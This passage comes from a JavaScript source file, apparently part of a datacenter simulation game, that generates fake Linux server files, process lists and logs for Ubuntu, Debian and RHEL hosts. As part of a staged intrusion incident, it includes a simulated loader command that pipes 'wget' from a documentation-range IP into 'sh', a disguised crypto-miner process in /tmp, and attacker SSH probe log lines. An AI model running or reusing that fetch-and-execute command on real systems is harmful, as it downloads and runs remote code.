/**
 * Árvore de arquivos dos servidores Linux (Ubuntu 24.04, Debian 12, RHEL 9).
 *
 * Cada distribuição tem a sua árvore: Debian 12 não tem /var/log/syslog
 * (só o journal), o RHEL grava em /var/log/messages e /var/log/secure, o
 * Ubuntu usa netplan, e assim por diante. O conteúdo vem do estado do jogo:
 * IPs do IPAM, VMs dos clientes (XML do libvirt, discos qcow2), incidentes
 * (journal cheio, minerador em /tmp, crontab do invasor), atualizações
 * pendentes (/run/reboot-required) e processos.
 */
(function () {
  const T = DCT.term;
  const EQ = DCT.data.equipment;
  const HW = DCT.data.hw;
  const U = DCT.util;
  const { D, F, L } = T.vfs;
  const vms = () => DCT.sim.vms;
  const { hash, z2, lpad, pad } = T;
  const LX = () => T.linux;
  const GB = 1024 * 1024 * 1024;
  const hex = (seed, n) => T.code(seed, n, '0123456789abcdef');

  /** Datas fixas (pacotes instalados) em formato [ano, mês, dia, hora, min]. */
  const PKG_DATE = { ubuntu: [2024, 8, 27, 14, 2], debian: [2024, 8, 31, 9, 40], rhel: [2024, 4, 18, 11, 25] };

  function distroId(dev) { return dev && dev.config ? DCT.sim.hw.osOf(dev.config).distro || 'ubuntu' : 'ubuntu'; }

  // ---------------- Processos ----------------
  /** Lista de processos do host: base do sistema + VMs + minerador + sessão atual. */
  function procs(env) {
    const { state, dev } = env;
    const id = distroId(dev);
    const sp = DCT.sim.hw.specs(dev);
    const memKB = sp.ramGB * 1024 * 1024;
    const boot = dev.bootAt != null ? dev.bootAt : state.time.hour;
    const up = Math.max(0, state.time.hour - boot);
    const list = [];
    const add = (pid, ppid, user, cmd, o) => list.push(Object.assign({ pid, ppid, user, cmd, comm: (o && o.comm) || cmd.replace(/^\[|\]$/g, '').split(' ')[0].split('/').pop().replace(/:$/, ''), cpu: 0, rss: 4096, vsz: 16384, stat: 'Ss', start: boot, time: 0, tty: '?' }, o));
    const kt = (pid, name) => add(pid, 2, 'root', '[' + name + ']', { rss: 0, vsz: 0, stat: 'I<', comm: name });
    const rhel = id === 'rhel';
    add(1, 0, 'root', rhel ? '/usr/lib/systemd/systemd --switched-root --system --deserialize 31' : '/sbin/init', { comm: 'systemd', rss: 13092, vsz: 167744, time: up * 0.6 });
    add(2, 0, 'root', '[kthreadd]', { rss: 0, vsz: 0, stat: 'S', comm: 'kthreadd' });
    kt(3, 'pool_workqueue_release'); kt(4, 'kworker/R-rcu_g'); kt(14, 'ksoftirqd/0'); kt(15, 'rcu_preempt'); kt(16, 'migration/0'); kt(95, 'kswapd0'); kt(388, 'kworker/u' + (sp.vcpu * 2) + ':3-events_unbound');
    add(612, 1, 'root', rhel ? '/usr/lib/systemd/systemd-journald' : '/usr/lib/systemd/systemd-journald', { comm: 'systemd-journal', rss: 28400, vsz: 80412, stat: 'S<s', time: up * 2.1 });
    add(655, 1, 'root', '/usr/lib/systemd/systemd-udevd', { comm: 'systemd-udevd', rss: 8320, vsz: 25964 });
    if (id === 'ubuntu') add(702, 1, 'root', '/sbin/multipathd -d -s', { comm: 'multipathd', rss: 27012, vsz: 289308, stat: 'SLsl' });
    if (rhel) {
      add(781, 1, 'root', '/sbin/auditd', { comm: 'auditd', rss: 4224, vsz: 87148, stat: 'S<sl' });
      add(1009, 1, 'root', '/usr/sbin/NetworkManager --no-daemon', { comm: 'NetworkManager', rss: 18944, vsz: 345268, stat: 'Ssl' });
      add(1011, 1, 'root', '/usr/bin/python3 -s /usr/sbin/firewalld --nofork --nopid', { comm: 'firewalld', rss: 44160, vsz: 401284, stat: 'Ssl' });
      add(1012, 1, 'chrony', '/usr/sbin/chronyd -F 2', { comm: 'chronyd', rss: 3712, vsz: 85320, stat: 'S' });
      add(1013, 1, 'root', '/usr/bin/python3 -Es /usr/sbin/tuned -l -P', { comm: 'tuned', rss: 31008, vsz: 403492, stat: 'Ssl' });
    } else {
      add(1001, 1, 'systemd-network', '/usr/lib/systemd/systemd-networkd', { comm: 'systemd-network', rss: 8960, vsz: 19736 });
      add(1003, 1, 'systemd-timesync', '/usr/lib/systemd/systemd-timesyncd', { comm: 'systemd-timesyn', rss: 7040, vsz: 90992, stat: 'Ssl' });
      if (id === 'ubuntu') add(1004, 1, 'systemd-resolve', '/usr/lib/systemd/systemd-resolved', { comm: 'systemd-resolve', rss: 12800, vsz: 21452 });
    }
    add(1018, 1, rhel ? 'dbus' : 'messagebus', '/usr/bin/dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only', { comm: 'dbus-daemon', rss: 5248, vsz: 9792 });
    add(1022, 1, 'root', '/usr/lib/systemd/systemd-logind', { comm: 'systemd-logind', rss: 7808, vsz: 17984 });
    add(1024, 1, 'root', '/usr/sbin/irqbalance', { comm: 'irqbalance', rss: 3968, vsz: 82852, stat: 'Ssl' });
    add(1102, 1, 'root', '/usr/sbin/rasdaemon -f -r', { comm: 'rasdaemon', rss: 6528, vsz: 13424 });
    if (id !== 'debian') add(1030, 1, rhel ? 'root' : 'syslog', '/usr/sbin/rsyslogd -n' + (rhel ? '' : ' -iNONE'), { comm: 'rsyslogd', rss: 6016, vsz: 222508, stat: 'Ssl' });
    add(1104, 1, 'root', rhel ? 'sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups' : 'sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups', { comm: 'sshd', rss: 7936, vsz: 12020 });
    add(1110, 1, 'root', rhel ? '/usr/sbin/crond -n' : '/usr/sbin/cron -f -P', { comm: rhel ? 'crond' : 'cron', rss: 2688, vsz: 7228 });
    add(1121, 1, 'root', '/sbin/agetty -o -p -- \\u --noclear - linux', { comm: 'agetty', rss: 2048, vsz: 6176, tty: 'tty1', stat: 'Ss+' });
    add(1122, 1, 'root', '/sbin/agetty -o -p -- \\u --keep-baud 115200,57600,38400,9600 - vt220', { comm: 'agetty', rss: 2176, vsz: 6220, tty: 'ttyS1', stat: 'Ss+' });
    if (id === 'ubuntu') add(1140, 1, 'root', '/usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown --wait-for-signal', { comm: 'unattended-upgr', rss: 23040, vsz: 109696, stat: 'Ssl' });
    add(1180, 1, 'root', '/usr/lib/polkit-1/polkitd --no-debug', { comm: 'polkitd', user: rhel ? 'polkitd' : 'polkitd', rss: 9088, vsz: 308164, stat: 'Ssl' });
    add(1201, 1, 'root', '/usr/lib/systemd/systemd-machined', { comm: 'systemd-machine', rss: 6912, vsz: 17424 });
    add(1866, 1, 'root', '/usr/sbin/virtlogd', { comm: 'virtlogd', rss: 7552, vsz: 82536, stat: 'Ssl' });
    add(1873, 1, 'root', '/usr/sbin/libvirtd --timeout 120', { comm: 'libvirtd', rss: 41236, vsz: 1784312, stat: 'Ssl', time: up * 15 });
    const qUser = rhel ? 'qemu' : 'libvirt-qemu';
    for (const c of vms().ofHost(state, dev.id)) {
      const st = vms().state(state, c);
      if (st === 'shut off') continue;
      const name = vms().name(state, c);
      const running = st === 'running';
      const cpu = running ? Math.min(c.req.vcpu * 100, c.req.vcpu * 55 * (1 + (hash(c.id + state.time.hour) % 40) / 100)) : st === 'crashed' ? c.req.vcpu * 100 : 0;
      add(2200 + hash(c.id) % 900, 1, qUser, '/usr/bin/qemu-system-x86_64 -name guest=' + name + ',debug-threads=on -S -object {"qom-type":"secret","id":"masterKey0","format":"raw","file":"/var/lib/libvirt/qemu/domain-' + (hash(c.id) % 40 + 1) + '-' + name + '/master-key.aes"} -machine ' + machineType(id) + ',usb=off,vmport=off,dump-guest-core=off,memory-backend=pc.ram -accel kvm -cpu host,migratable=on -m size=' + c.req.ramGB * 1048576 + 'k -smp ' + c.req.vcpu + ',sockets=' + c.req.vcpu + ',cores=1,threads=1 -uuid ' + LX().uuid('vm' + c.id) + ' -no-user-config -nodefaults -drive file=/var/lib/libvirt/images/' + name + '.qcow2,format=qcow2,if=none,id=drive-virtio-disk0',
        { comm: 'qemu-system-x86', rss: c.req.ramGB * 1048576, vsz: Math.round(c.req.ramGB * 1.06 * 1048576), stat: st === 'paused' ? 'Sl' : 'Sl', cpu, start: c.startedAt || boot, time: (state.time.hour - (c.startedAt || boot)) * 36 * c.req.vcpu, vm: c });
    }
    const mn = LX().miner(state, dev);
    if (mn) {
      add(mn.pid - 37, 1, 'root', '/bin/sh -c wget -q -O - http://198.51.100.77/ldr.sh | sh', { comm: 'sh', rss: 1536, vsz: 4612, stat: 'S', start: mn.openedAt, loader: true });
      add(mn.pid, 1, 'root', '/tmp/.X11-unix/kdevtmpfsi', { comm: 'kdevtmpfsi', rss: 1992216, vsz: 2418332, stat: 'Ssl', cpu: sp.vcpu * 38, start: mn.openedAt, time: Math.max(1, state.time.hour - mn.openedAt) * 37 * 60, miner: true });
    }
    const sess = sessionPid(state, dev);
    add(sess - 3, 1104, 'root', 'sshd: root@pts/0', { comm: 'sshd', rss: 11264, vsz: 17176, start: state.time.hour });
    add(sess, sess - 3, 'root', '-bash', { comm: 'bash', rss: 5376, vsz: 8732, stat: 'Ss', tty: 'pts/0', start: state.time.hour, self: true });
    for (const p of list) p.mem = Math.min(99.9, (100 * p.rss) / memKB);
    return list.sort((a, b) => a.pid - b.pid);
  }
  const sessionPid = (state, dev) => 40000 + (hash('bash' + dev.id + state.time.hour) % 9000);
  const machineType = (id) => (id === 'rhel' ? 'pc-q35-rhel9.4.0' : id === 'debian' ? 'pc-q35-7.2' : 'pc-q35-noble');

  // ---------------- Usuários ----------------
  const PASSWD = {
    ubuntu: ['root:x:0:0:root:/root:/bin/bash', 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin', 'bin:x:2:2:bin:/bin:/usr/sbin/nologin', 'sys:x:3:3:sys:/dev:/usr/sbin/nologin', 'sync:x:4:65534:sync:/bin:/bin/sync', 'games:x:5:60:games:/usr/games:/usr/sbin/nologin', 'man:x:6:12:man:/var/cache/man:/usr/sbin/nologin', 'lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin', 'mail:x:8:8:mail:/var/mail:/usr/sbin/nologin', 'news:x:9:9:news:/var/spool/news:/usr/sbin/nologin', 'uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin', 'proxy:x:13:13:proxy:/bin:/usr/sbin/nologin', 'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin', 'backup:x:34:34:backup:/var/backups:/usr/sbin/nologin', 'list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin', 'irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin', '_apt:x:42:65534::/nonexistent:/usr/sbin/nologin', 'nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin', 'systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin', 'systemd-timesync:x:996:996:systemd Time Synchronization:/:/usr/sbin/nologin', 'dhcpcd:x:100:65534:DHCP Client Daemon,,,:/usr/lib/dhcpcd:/bin/false', 'messagebus:x:101:101::/nonexistent:/usr/sbin/nologin', 'systemd-resolve:x:992:992:systemd Resolver:/:/usr/sbin/nologin', 'pollinate:x:102:1::/var/cache/pollinate:/bin/false', 'polkitd:x:991:991:User for polkitd:/:/usr/sbin/nologin', 'syslog:x:103:104::/nonexistent:/usr/sbin/nologin', 'uuidd:x:104:105::/run/uuidd:/usr/sbin/nologin', 'tcpdump:x:105:107::/nonexistent:/usr/sbin/nologin', 'tss:x:106:108:TPM software stack,,,:/var/lib/tpm:/bin/false', 'landscape:x:107:109::/var/lib/landscape:/usr/sbin/nologin', 'fwupd-refresh:x:989:989:Firmware update daemon:/var/lib/fwupd:/usr/sbin/nologin', 'sshd:x:109:65534::/run/sshd:/usr/sbin/nologin', 'ops:x:1000:1000:ops:/home/ops:/bin/bash', 'libvirt-qemu:x:64055:993:Libvirt Qemu,,,:/var/lib/libvirt:/usr/sbin/nologin', 'libvirt-dnsmasq:x:110:113:Libvirt Dnsmasq,,,:/var/lib/libvirt/dnsmasq:/usr/sbin/nologin'],
    debian: ['root:x:0:0:root:/root:/bin/bash', 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin', 'bin:x:2:2:bin:/bin:/usr/sbin/nologin', 'sys:x:3:3:sys:/dev:/usr/sbin/nologin', 'sync:x:4:65534:sync:/bin:/bin/sync', 'games:x:5:60:games:/usr/games:/usr/sbin/nologin', 'man:x:6:12:man:/var/cache/man:/usr/sbin/nologin', 'lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin', 'mail:x:8:8:mail:/var/mail:/usr/sbin/nologin', 'news:x:9:9:news:/var/spool/news:/usr/sbin/nologin', 'uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin', 'proxy:x:13:13:proxy:/bin:/usr/sbin/nologin', 'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin', 'backup:x:34:34:backup:/var/backups:/usr/sbin/nologin', 'list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin', 'irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin', '_apt:x:42:65534::/nonexistent:/usr/sbin/nologin', 'nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin', 'systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin', 'systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin', 'messagebus:x:100:107::/nonexistent:/usr/sbin/nologin', 'sshd:x:101:65534::/run/sshd:/usr/sbin/nologin', 'ops:x:1000:1000:ops,,,:/home/ops:/bin/bash', 'libvirt-qemu:x:64055:108:Libvirt Qemu,,,:/var/lib/libvirt:/usr/sbin/nologin', 'polkitd:x:996:996:polkit:/nonexistent:/usr/sbin/nologin'],
    rhel: ['root:x:0:0:root:/root:/bin/bash', 'bin:x:1:1:bin:/bin:/sbin/nologin', 'daemon:x:2:2:daemon:/sbin:/sbin/nologin', 'adm:x:3:4:adm:/var/adm:/sbin/nologin', 'lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin', 'sync:x:5:0:sync:/sbin:/bin/sync', 'shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown', 'halt:x:7:0:halt:/sbin:/sbin/halt', 'mail:x:8:12:mail:/var/spool/mail:/sbin/nologin', 'operator:x:11:0:operator:/root:/sbin/nologin', 'games:x:12:100:games:/usr/games:/sbin/nologin', 'ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin', 'nobody:x:65534:65534:Kernel Overflow User:/:/sbin/nologin', 'systemd-coredump:x:999:997:systemd Core Dumper:/:/sbin/nologin', 'dbus:x:81:81:System message bus:/:/sbin/nologin', 'polkitd:x:998:996:User for polkitd:/:/sbin/nologin', 'tss:x:59:59:Account used for TPM access:/:/usr/sbin/nologin', 'sssd:x:997:994:User for sssd:/:/sbin/nologin', 'chrony:x:996:993:chrony system user:/var/lib/chrony:/sbin/nologin', 'sshd:x:74:74:Privilege-separated SSH:/usr/share/empty.sshd:/sbin/nologin', 'qemu:x:107:107:qemu user:/:/sbin/nologin', 'ops:x:1000:1000:ops:/home/ops:/bin/bash'],
  };
  const GROUPS = {
    ubuntu: ['root:x:0:', 'daemon:x:1:', 'bin:x:2:', 'sys:x:3:', 'adm:x:4:syslog,ops', 'tty:x:5:', 'disk:x:6:', 'lp:x:7:', 'mail:x:8:', 'sudo:x:27:ops', 'www-data:x:33:', 'users:x:100:', 'systemd-journal:x:999:', 'kvm:x:994:', 'libvirt:x:995:ops', 'libvirt-qemu:x:993:libvirt-qemu', 'nogroup:x:65534:', 'ops:x:1000:'],
    debian: ['root:x:0:', 'daemon:x:1:', 'bin:x:2:', 'sys:x:3:', 'adm:x:4:', 'tty:x:5:', 'disk:x:6:', 'mail:x:8:', 'sudo:x:27:ops', 'users:x:100:ops', 'systemd-journal:x:999:', 'kvm:x:104:', 'libvirt:x:105:ops', 'libvirt-qemu:x:108:libvirt-qemu', 'nogroup:x:65534:', 'ops:x:1000:'],
    rhel: ['root:x:0:', 'bin:x:1:', 'daemon:x:2:', 'sys:x:3:', 'adm:x:4:', 'tty:x:5:', 'disk:x:6:', 'wheel:x:10:ops', 'mail:x:12:', 'users:x:100:', 'kvm:x:36:qemu', 'qemu:x:107:', 'libvirt:x:982:', 'systemd-journal:x:190:', 'ops:x:1000:'],
  };

  // ---------------- Conteúdo de arquivos ----------------
  const pkgDate = (id) => PKG_DATE[id];
  function etcHosts(env, id) {
    const { state, dev } = env;
    const host = T.hostName(dev);
    const out = ['127.0.0.1 localhost', (id === 'rhel' ? '127.0.0.1' : '127.0.1.1') + ' ' + host, ''];
    const cl = DCT.sim.virt && DCT.sim.virt.clusterOf(state, dev.id);
    if (cl) {
      out.push('# cluster ' + cl.name);
      for (const hid of cl.hosts) { const d = DCT.sim.infra.deviceById(state, hid); const ip = d && T.primaryIp(state, d); if (ip) out.push(ip + '\t' + T.hostName(d)); }
      out.push('');
    }
    out.push('# The following lines are desirable for IPv6 capable hosts', '::1     ip6-localhost ip6-loopback', 'fe00::0 ip6-localnet', 'ff00::0 ip6-mcastprefix', 'ff02::1 ip6-allnodes', 'ff02::2 ip6-allrouters');
    return out;
  }
  function fstab(dev, id) {
    const Lo = LX().layout(dev);
    const efi = Lo.parts.find((p) => p.mnt === '/boot/efi');
    const boot = Lo.parts.find((p) => p.mnt === '/boot');
    if (id === 'rhel') {
      return ['', '#', '# /etc/fstab', '# Created by anaconda on ' + 'Thu Apr 18 11:25:04 2024', '#', "# Accessible filesystems, by reference, are maintained under '/dev/disk/'.", '# See man pages fstab(5), findfs(8), mount(8) and/or blkid(8) for more info.', '#', "# After editing this file, run 'systemctl daemon-reload' to update systemd", '# units generated from this file.', '#',
        '/dev/mapper/rhel-root   /                       xfs     defaults        0 0', 'UUID=' + boot.uuid + ' /boot                   xfs     defaults        0 0', 'UUID=' + efi.uuid + '          /boot/efi               vfat    umask=0077,shortname=winnt 0 2', '/dev/mapper/rhel-swap   none                    swap    defaults        0 0'];
    }
    if (id === 'debian') {
      const root = Lo.parts.find((p) => p.mnt === '/');
      const sw = Lo.parts.find((p) => p.fs === 'swap');
      return ['# /etc/fstab: static file system information.', '#', "# Use 'blkid' to print the universally unique identifier for a", '# device; this may be used with UUID= as a more robust way to name devices', '# that works even if disks are added and removed. See fstab(5).', '#', '# systemd generates mount units based on this file, see systemd.mount(5).', "# Please run 'systemctl daemon-reload' after making changes here.", '#', '# <file system> <mount point>   <type>  <options>       <dump>  <pass>', '# / was on /dev/sda2 during installation', 'UUID=' + root.uuid + ' /               ext4    errors=remount-ro 0       1', '# /boot/efi was on /dev/sda1 during installation', 'UUID=' + efi.uuid + '  /boot/efi       vfat    umask=0077      0       1', '# swap was on /dev/sda3 during installation', 'UUID=' + sw.uuid + ' none            swap    sw              0       0'];
    }
    return ['# /etc/fstab: static file system information.', '#', "# Use 'blkid' to print the universally unique identifier for a", '# device; this may be used with UUID= as a more robust way to name devices', '# that works even if disks are added and removed. See fstab(5).', '#', '# <file system> <mount point>   <type>  <options>       <dump>  <pass>', '# / was on /dev/ubuntu-vg/ubuntu-lv during curtin installation', '/dev/disk/by-id/dm-uuid-LVM-' + hex('lvm' + dev.id, 64) + ' / ext4 defaults 0 1', '# /boot was on /dev/sda2 during curtin installation', '/dev/disk/by-uuid/' + boot.uuid + ' /boot ext4 defaults 0 1', '# /boot/efi was on /dev/sda1 during curtin installation', '/dev/disk/by-uuid/' + efi.uuid + ' /boot/efi vfat defaults 0 1', '/swap.img\tnone\tswap\tsw\t0\t0'];
  }
  function netConfig(env, id) {
    const { state, dev } = env;
    const ifs = LX().dataIfaces(dev).map((i) => i.name);
    const prim = state.ipam.ips.find((i) => i.dev === dev.id && i.role === 'primary');
    const addr = prim ? prim.address + '/' + prim.len : '10.0.1.250/24';
    const gw = prim ? prim.address.replace(/\.\d+$/, '.1') : '10.0.1.1';
    if (id === 'ubuntu') {
      return { name: '00-installer-config.yaml', lines: ['# This is the network config written by \'subiquity\'', 'network:', '  version: 2', '  renderer: networkd', '  ethernets:'].concat(ifs.map((n) => '    ' + n + ': {}'), ['  bonds:', '    bond0:', '      interfaces: [' + ifs.join(', ') + ']', '      mtu: 9000', '      parameters:', '        mode: active-backup', '        mii-monitor-interval: 100', '  bridges:', '    br0:', '      interfaces: [bond0]', '      mtu: 9000', '      addresses: [' + addr + ']', '      routes:', '        - to: default', '          via: ' + gw, '      nameservers:', '        addresses: [1.1.1.1, 8.8.8.8]', '        search: [dc.local]', '      parameters:', '        stp: false', '        forward-delay: 0']) };
    }
    if (id === 'debian') {
      return { name: 'interfaces', lines: ['# This file describes the network interfaces available on your system', '# and how to activate them. For more information, see interfaces(5).', '', 'source /etc/network/interfaces.d/*', '', '# The loopback network interface', 'auto lo', 'iface lo inet loopback', ''].concat(ifs.map((n) => 'iface ' + n + ' inet manual'), ['', 'auto bond0', 'iface bond0 inet manual', '    bond-slaves ' + ifs.join(' '), '    bond-mode active-backup', '    bond-miimon 100', '    mtu 9000', '', 'auto br0', 'iface br0 inet static', '    address ' + addr, '    gateway ' + gw, '    bridge_ports bond0', '    bridge_stp off', '    bridge_fd 0', '    dns-nameservers 1.1.1.1 8.8.8.8', '    dns-search dc.local']) };
    }
    return { name: 'br0.nmconnection', lines: ['[connection]', 'id=br0', 'uuid=' + LX().uuid('nm-br0' + dev.id), 'type=bridge', 'interface-name=br0', '', '[ethernet]', 'mtu=9000', '', '[bridge]', 'stp=false', '', '[ipv4]', 'address1=' + addr + ',' + gw, 'dns=1.1.1.1;8.8.8.8;', 'dns-search=dc.local;', 'method=manual', '', '[ipv6]', 'addr-gen-mode=eui64', 'method=disabled', '', '[proxy]'] };
  }
  function domainXml(env, c) {
    const { state, dev } = env;
    const id = distroId(dev);
    const name = vms().name(state, c);
    const vlan = c.vlan || ((state.ipam.vlans.find((v) => v.tenant === c.id) || {}).vid) || 0;
    return ['<!--', 'WARNING: THIS IS AN AUTO-GENERATED FILE. CHANGES TO IT ARE LIKELY TO BE', 'OVERWRITTEN AND LOST. Changes to this xml configuration should be made using:', '  virsh edit ' + name, 'or other application using the libvirt API.', '-->', '',
      "<domain type='kvm'>", '  <name>' + name + '</name>', '  <uuid>' + LX().uuid('vm' + c.id) + '</uuid>', '  <description>' + c.client + '</description>',
      "  <memory unit='KiB'>" + c.req.ramGB * 1048576 + '</memory>', "  <currentMemory unit='KiB'>" + c.req.ramGB * 1048576 + '</currentMemory>', "  <vcpu placement='static'>" + c.req.vcpu + '</vcpu>',
      '  <os>', "    <type arch='x86_64' machine='" + machineType(id) + "'>hvm</type>", "    <boot dev='hd'/>", '  </os>', '  <features>', '    <acpi/>', '    <apic/>', '    <pvpanic/>', '  </features>', "  <cpu mode='host-passthrough' check='none' migratable='on'/>", "  <clock offset='utc'>", "    <timer name='rtc' tickpolicy='catchup'/>", "    <timer name='pit' tickpolicy='delay'/>", "    <timer name='hpet' present='no'/>", '  </clock>', '  <on_poweroff>destroy</on_poweroff>', '  <on_reboot>restart</on_reboot>', '  <on_crash>destroy</on_crash>',
      '  <devices>', '    <emulator>' + (id === 'rhel' ? '/usr/libexec/qemu-kvm' : '/usr/bin/qemu-system-x86_64') + '</emulator>', "    <disk type='file' device='disk'>", "      <driver name='qemu' type='qcow2' cache='none' io='native' discard='unmap'/>", "      <source file='/var/lib/libvirt/images/" + name + ".qcow2'/>", "      <target dev='vda' bus='virtio'/>", "      <address type='pci' domain='0x0000' bus='0x04' slot='0x00' function='0x0'/>", '    </disk>',
      "    <interface type='bridge'>", "      <mac address='" + T.mac('nic' + c.id, 'QEMU') + "'/>", "      <source bridge='br0'/>", '      <vlan>', "        <tag id='" + vlan + "'/>", '      </vlan>', "      <model type='virtio'/>", "      <address type='pci' domain='0x0000' bus='0x01' slot='0x00' function='0x0'/>", '    </interface>',
      "    <serial type='pty'>", "      <target type='isa-serial' port='0'>", "        <model name='isa-serial'/>", '      </target>', '    </serial>', "    <console type='pty'>", "      <target type='serial' port='0'/>", '    </console>', "    <channel type='unix'>", "      <target type='virtio' name='org.qemu.guest_agent.0'/>", '    </channel>', "    <graphics type='vnc' port='-1' autoport='yes' listen='127.0.0.1'>", "      <listen type='address' address='127.0.0.1'/>", '    </graphics>', "    <memballoon model='virtio'/>", '  </devices>', '</domain>'];
  }
  function qemuLog(env, c) {
    const { state, dev } = env;
    const id = distroId(dev);
    const name = vms().name(state, c);
    const start = c.startedAt != null ? c.startedAt : dev.bootAt || 0;
    const ts = (h, s) => { const k = T.clock(h, s); return k.Y + '-' + z2(k.M) + '-' + z2(k.D) + ' ' + z2(k.hh + 3 > 23 ? k.hh - 21 : k.hh + 3) + ':' + z2(k.mm) + ':' + z2(k.ss) + '.' + String(hash(name + h + s) % 1000).padStart(3, '0') + '+0000'; };
    const ver = id === 'rhel' ? 'libvirt version: 10.0.0, package: 6.7.el9_4 (Red Hat, Inc. <http://bugzilla.redhat.com/bugzilla>), qemu version: 8.2.0qemu-kvm-8.2.0-11.el9_4.6' : id === 'debian' ? 'libvirt version: 9.0.0, package: 4+deb12u2 (Debian), qemu version: 7.2.11Debian 1:7.2+dfsg-7+deb12u7' : 'libvirt version: 10.0.0, package: 2ubuntu8.4 (Ubuntu), qemu version: 8.2.2Debian 1:8.2.2+ds-0ubuntu1.4';
    const out = [ts(start, 12) + ': starting up ' + ver + ', kernel: ' + LX().cur().kernel + ', hostname: ' + T.hostName(dev),
      'LC_ALL=C \\', 'PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin \\', 'HOME=/var/lib/libvirt/qemu/domain-' + (hash(c.id) % 40 + 1) + '-' + name + ' \\', '/usr/bin/qemu-system-x86_64 \\', '-name guest=' + name + ',debug-threads=on \\', '-machine ' + machineType(id) + ',usb=off,vmport=off,dump-guest-core=off \\', '-accel kvm \\', '-cpu host,migratable=on \\', '-m size=' + c.req.ramGB * 1048576 + 'k \\', '-smp ' + c.req.vcpu + ',sockets=' + c.req.vcpu + ',cores=1,threads=1 \\', '-uuid ' + LX().uuid('vm' + c.id) + ' \\', '-blockdev \'{"driver":"file","filename":"/var/lib/libvirt/images/' + name + '.qcow2","node-name":"libvirt-1-storage","auto-read-only":true,"discard":"unmap"}\' \\', '-msg timestamp=on', 'char device redirected to /dev/pts/' + (hash(c.id) % 8 + 1) + ' (label charserial0)'];
    for (const ev of LX().logEvents(state, dev)) {
      if (ev.ev === 'hw:vm_crash' && ev.info === c.id) out.push(ts(ev.h, T.evSec(ev, 0)) + ': qemu-system-x86_64: Guest crashed (pvpanic)', ts(ev.h, T.evSec(ev, 0) + 1) + ': shutting down, reason=crashed');
      if (ev.ev === 'hw:disk_full') out.push(ts(ev.h, T.evSec(ev, 0)) + ': qemu-system-x86_64: block I/O error in device \'libvirt-1-format\': No space left on device (28)');
    }
    return out;
  }
  /** auth.log / secure: logins do NOC e, se o host foi invadido, a varredura do atacante. */
  function authLog(env, stamp) {
    const { state, dev } = env;
    const host = T.hostName(dev);
    const out = [];
    const id = distroId(dev);
    const now = state.time.hour;
    const L2 = (h, s, unit, msg) => out.push({ h, s, t: stamp(T.clock(h, s)) + ' ' + host + ' ' + unit + ': ' + msg });
    for (let h = Math.max(0, now - 30); h <= now; h++) {
      if (h % 6 === 0 || h === now) {
        const pid = 40000 + hash('ssh' + dev.id + h) % 9000;
        const port = 49152 + hash('p' + h) % 16000;
        L2(h, h === now ? 0 : 600 + hash(h) % 900, 'sshd[' + pid + ']', 'Accepted publickey for root from ' + T.NOC.ip + ' port ' + port + ' ssh2: ED25519 SHA256:q8Yh3vYH0bVr7QZpN6o2c0yR5u1C8XhU2mJk9w3fLzE');
        L2(h, (h === now ? 0 : 600 + hash(h) % 900) + 1, 'sshd[' + pid + ']', 'pam_unix(sshd:session): session opened for user root(uid=0) by root(uid=0)');
        L2(h, (h === now ? 0 : 600 + hash(h) % 900) + 1, 'systemd-logind[1022]', 'New session ' + (h % 900 + 3) + ' of user root.');
      }
      if (id !== 'rhel') L2(h, 1, 'CRON[' + (30000 + hash('cron' + h) % 9000) + ']', 'pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)');
    }
    const mn = state.incidents.find((x) => x.kind === 'host_compromise' && x.targetId === dev.id);
    if (mn && mn.openedAt >= now - 30) {
      const h0 = Math.max(0, mn.openedAt - 1);
      for (let i = 0; i < 14; i++) {
        const pid = 20000 + hash('atk' + i + dev.id) % 9000;
        const port = 30000 + hash('ap' + i) % 30000;
        if (i % 3 === 2) L2(h0, 2400 + i * 61, 'sshd[' + pid + ']', 'error: kex_exchange_identification: Connection closed by remote host');
        else if (i % 3 === 1) L2(h0, 2400 + i * 61, 'sshd[' + pid + ']', 'Timeout before authentication for 198.51.100.77 port ' + port);
        else L2(h0, 2400 + i * 61, 'sshd[' + pid + ']', 'Connection closed by 198.51.100.77 port ' + port + ' [preauth]');
      }
      L2(mn.openedAt, 140, 'sshd[' + (mn.pid - 41) + ']', 'fatal: Timeout before authentication for 198.51.100.77 port 41862');
    }
    out.sort((a, b) => a.h - b.h || a.s - b.s);
    return out.map((x) => x.t);
  }
  const rfc3339 = (c) => c.Y + '-' + z2(c.M) + '-' + z2(c.D) + 'T' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss) + '.' + String(hash(c.D + ':' + c.hh + ':' + c.mm + ':' + c.ss) % 1000000).padStart(6, '0') + '-03:00';
  const bsd = (c) => c.mon + ' ' + String(c.D).padStart(2, ' ') + ' ' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss);

  function syslogFile(env, opts) {
    const { state, dev } = env;
    const id = distroId(dev);
    const stamp = id === 'ubuntu' ? (c) => rfc3339(c) : (c) => bsd(c);
    return LX().journalLines(state, dev, Object.assign({ stamp }, opts)).filter((l) => !(typeof l === 'object' && l.c === 'dim')).map((l) => (typeof l === 'string' ? l : l.t));
  }
  function aptHistory(env) {
    const { state, dev } = env;
